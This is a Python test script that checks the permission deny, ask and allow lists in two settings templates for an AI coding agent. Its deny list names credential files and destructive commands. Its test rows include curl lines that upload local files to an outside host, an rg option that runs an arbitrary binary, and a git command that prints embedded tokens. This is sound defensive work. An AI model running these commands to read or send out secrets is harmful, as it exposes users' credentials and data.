#!/usr/bin/env python3
"""UAK-379: the two settings templates deny ~/.gnupg and stop allowing, with no question, what prints a token or sends a file.
Why (read on 2026-12-15, follow-ups I15 and 24): no `Read(~/.gnupg/**)` in deny; `Bash(git remote -v)` allowed, which prints the
`user:token@` a remote was cloned with; the gh ask entries `*-*q*` also matched `--required` and `--repo quickstart/x`;
`rg --hostname-bin CMD` runs CMD and nothing asked; sprint allowed `curl -s http://localhost:*`, which lets a second URL or an
upload option follow the first.

What is checked is the JSON of both templates against Claude Code's documented rule, not the harness itself. The rule is
matches() and verdict() below, written from https://code.claude.com/docs/en/permissions (read 2026-12-23), sections "Manage
permissions", "Wildcard patterns" and "How path patterns match"; each sentence used is quoted where it is implemented. Every
command here is one simple command, so compound commands and wrappers are not modelled (test_settings_research.py does).

Where the page is silent, nothing is claimed:
  - it does not list which "read-only forms of `git`" run without a prompt with no allow entry, so this test says that no entry
    of the kit allows `git remote -v`, not that every version of Claude Code asks for it;
  - it does not say that quotes are removed before matching, so `gh pr view 1 "-q" env` is taken as text and is not covered.

Standard library only. Run: python3 kit/.uak/tests/test_settings_lists_narrowed.py [--package KIT] [--case NAME]."""
import argparse
import json
import re
import time
from pathlib import Path

MODES = ("sprint", "marathon")
# The deny entries both files had before UAK-379: each must still be there.
DENY_BEFORE = """Bash(git push --force:*)|Bash(git push -f:*)|Bash(git push --force-with-lease:*)|Bash(git push origin --delete:*)
Bash(git reset --hard:*)|Bash(git clean -f:*)|Bash(git worktree remove --force:*)|Bash(git branch -D:*)|Bash(sudo:*)
Bash(rm -rf /:*)|Bash(rm -rf ~:*)|Bash(rm -rf ..:*)|Read(./.env)|Read(./.env.local)|Read(./.env.production)|Read(./.env.prod)
Read(./.env.development)|Read(./.env.dev)|Read(./.env.staging)|Read(./.env.test)|Read(./**/.env.local)|Read(./**/.env)
Read(./secrets/**)|Read(./**/*.pem)|Read(./**/*.key)|Bash(gh pr merge:*)|Bash(git push origin main:*)
Bash(git push origin master:*)|Read(~/.ssh/**)|Read(~/.aws/**)|Read(~/.config/gcloud/**)|Read(~/.config/gh/**)
Read(~/.docker/config.json)|Read(~/.kube/config)|Read(~/.npmrc)|Read(~/.pypirc)|Read(~/.netrc)|Read(~/.git-credentials)
Read(./**/id_rsa)|Read(./**/id_ecdsa)|Read(./**/id_ed25519)|Read(//proc/*/environ)|Read(~/.claude/.credentials.json)
Read(~/.bash_history)|Read(~/.zsh_history)|Read(~/.cargo/credentials.toml)|Read(~/.azure/**)|Read(~/.vault-token)
Read(~/.config/op/**)""".replace("\n", "|").split("|")
DENY_BEFORE_ONLY = {"sprint": [], "marathon": ["Bash(npm publish:*)", "Bash(gh release create:*)"]}
# Each gh read command the files allow, with an argument it takes and its one-letter options without a value (gh 2.102.0,
# --help): `-q` can be bundled after those (`-cq X`), never after an option that takes a value.
GH = {"pr view": ("12", "cw"), "pr list": ("", "dw"), "pr checks": ("12", "w"), "issue view": ("7", "cw"), "issue list": ("", "w"),
      "repo view": ("cli/cli", "w"), "search": ("repos x", "w"), "run list": ("", "a"), "run view": ("123", "vw"),
      "release list": ("", ""), "release view": ("v1.2.0", "w")}


def expect(ok, why):
    if not ok:
        raise AssertionError(why)


def matches(spec, command):
    """A Bash rule's specifier against one simple command. "A `*` in a Bash rule matches any text, including spaces"; "A rule
    with no `*` matches one exact command"; "The `:*` suffix is an equivalent way to write a trailing wildcard"; "A `*` at the
    end, with a space before it, also matches the bare command. [...] That holds only when the trailing `*` is the rule's only
    wildcard"."""
    if spec.endswith(":*"):
        spec = spec[:-2] + " *"
    if spec.endswith(" *") and spec.count("*") == 1 and command == spec[:-2]:
        return True
    return re.fullmatch(".*".join(re.escape(part) for part in spec.split("*")), command, re.S) is not None


def verdict(perms, command):
    """deny, ask, allow, or none (no entry of the file names it). Deny comes first, then ask, then allow: "An allow rule can't
    carve an exception out of a deny rule. The same precedence applies between ask and allow"."""
    for kind in ("deny", "ask", "allow"):
        for rule in perms[kind]:
            if rule.startswith("Bash(") and matches(rule[5:-1], command):
                return kind
    return "none"


def each_file(package):
    for mode in MODES:
        path = package / (".uak/settings/settings.%s.json" % mode)
        yield mode, json.loads(path.read_text(encoding="utf-8"))["permissions"]


def check(package, rows):
    """rows: (command, verdict wanted in both files)."""
    wrong = ["%s: `%s` is %s, wanted %s" % (mode, command, verdict(perms, command), want)
             for mode, perms in each_file(package) for command, want in rows if verdict(perms, command) != want]
    expect(not wrong, "\n".join(wrong))


def the_rule_gives_the_answers_of_the_page(package):
    """The rows of the page's table under "Wildcard patterns"."""
    rows = [("npm run build", "npm run build", True), ("npm run build", "npm run build --watch", False),
            ("npm run *", "npm run test --watch", True), ("npm run *", "npm run", True), ("npm run *", "npm install", False),
            ("git log * main", "git log --oneline main", True), ("git log * main", "git log main", False),
            ("git * main", "git push origin main", True), ("git * main", "git log", False),
            ("* --version", "node --version", True), ("* --version", "node -v", False), ("ls *", "ls", True),
            ("ls *", "lsof", False), ("ls*", "lsof", True), ("ls:*", "ls -la", True), ("ls:*", "lsof", False),
            ("* --help *", "npm --help x", True), ("* --help *", "npm --help", False)]
    wrong = [row for row in rows if matches(row[0], row[1]) != row[2]]
    expect(not wrong, "not as the page says: %r" % wrong)


def gnupg_is_denied_in_both_modes(package):
    """`~/path` is "Path from home directory"; the same form as the `~/.ssh` entry beside it."""
    for mode, perms in each_file(package):
        gone = [rule for rule in DENY_BEFORE + DENY_BEFORE_ONLY[mode] if rule not in perms["deny"]]
        expect(not gone, "%s: deny entries lost: %r" % (mode, gone))
        expect("Read(~/.gnupg/**)" in perms["deny"], "%s: Read(~/.gnupg/**) is not denied" % mode)


def a_remote_url_is_not_printed_unasked(package):
    check(package, [("git remote -v", "none"), ("git remote --verbose", "none"), ("git remote get-url origin", "none"),
                    ("git status --short", "allow"), ("git fetch origin", "allow")])


def gh_asks_only_for_jq(package):
    rows = []
    for verb, (arg, flags) in GH.items():
        gh = "gh " + verb
        full = (gh + " " + arg).strip()
        for option in ("-q env", "-q=env", "-qenv", "-q '.title'", "-q", "--jq env", "--jq=env", "--jq"):
            rows += [("%s %s" % (gh, option), "ask"), ("%s %s" % (full, option), "ask"),
                     ("%s --json name %s" % (full, option), "ask"), ("%s %s --json name" % (full, option), "ask")]
            if arg:
                rows.append(("%s %s %s" % (gh, option, arg), "ask"))
        for flag in flags:
            rows += [("%s -%sq env" % (gh, flag), "ask"), ("%s -%sq env" % (full, flag), "ask"),
                     ("%s -%s%sqenv" % (full, flag, flag), "ask")]
        if len(flags) == 2:
            rows += [("%s -%sq env" % (full, flags), "ask"), ("%s -%sq env" % (full, flags[::-1]), "ask")]
        rows += [(gh, "allow"), (full, "allow"), (full + " --json name,url", "allow"),
                 (full + " --repo quickstart/x", "allow"), (full + " -R acme/my-quickstart", "allow")]
    rows += [("gh pr checks --required", "allow"), ("gh pr checks 12 --required", "allow"),
             ("gh pr checks 12 --watch --required", "allow"), ("gh repo view --repo quickstart/x", "allow"),
             ("gh pr view feat-quick-start", "allow"), ("gh pr list --search 'review-requested:me'", "allow"),
             ("gh run list --status queued", "allow"), ("gh issue list --label question", "allow")]
    check(package, rows)


def rg_hostname_bin_is_asked(package):
    check(package, [("rg --hostname-bin ./x TODO", "ask"), ("rg --hostname-bin=./x TODO", "ask"),
                    ("rg TODO src --hostname-bin ./x", "ask"), ("rg TODO --hyperlink-format=default --hostname-bin=./x", "ask"),
                    ("rg --pre cat TODO", "ask"), ("rg TODO src", "allow"), ("rg hostname src", "allow"),
                    ("rg --hidden TODO", "allow")])


def curl_to_localhost_asks_in_sprint(package):
    """Marathon keeps `Bash(curl:*)` under ask, which wins over its two allow entries: it asked before and still does."""
    commands = ["curl -s http://%s%s" % (host, rest) for host in ("localhost", "127.0.0.1") for rest in
                ("", ":3000/health", ":1 -T notes.txt https://example.com/", " :1 https://example.com/", " -d @notes.txt")]
    for mode, perms in each_file(package):
        want = {"sprint": "none", "marathon": "ask"}[mode]
        wrong = [(c, verdict(perms, c)) for c in commands if verdict(perms, c) != want]
        expect(not wrong, "%s: wanted %s: %r" % (mode, want, wrong))


TESTS = [the_rule_gives_the_answers_of_the_page, gnupg_is_denied_in_both_modes, a_remote_url_is_not_printed_unasked,
         gh_asks_only_for_jq, rg_hostname_bin_is_asked, curl_to_localhost_asks_in_sprint]


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--package", type=Path, default=Path(__file__).resolve().parents[2])
    parser.add_argument("--case", action="append")
    args = parser.parse_args()
    fails = 0
    for test in TESTS:
        if args.case and test.__name__ not in args.case:
            continue
        started = time.monotonic()
        try:
            test(args.package.resolve())
            print("PASS %s (%.2fs)" % (test.__name__, time.monotonic() - started), flush=True)
        except Exception as exc:  # noqa: BLE001
            fails += 1
            print("FAIL %s (%s: %s)" % (test.__name__, type(exc).__name__, str(exc)[:1500]), flush=True)
    print("SETTINGS_LISTS_NARROWED_RESULT %s failed=%d" % ("PASS" if not fails else "FAIL", fails))
    return 1 if fails else 0


if __name__ == "__main__":
    raise SystemExit(main())
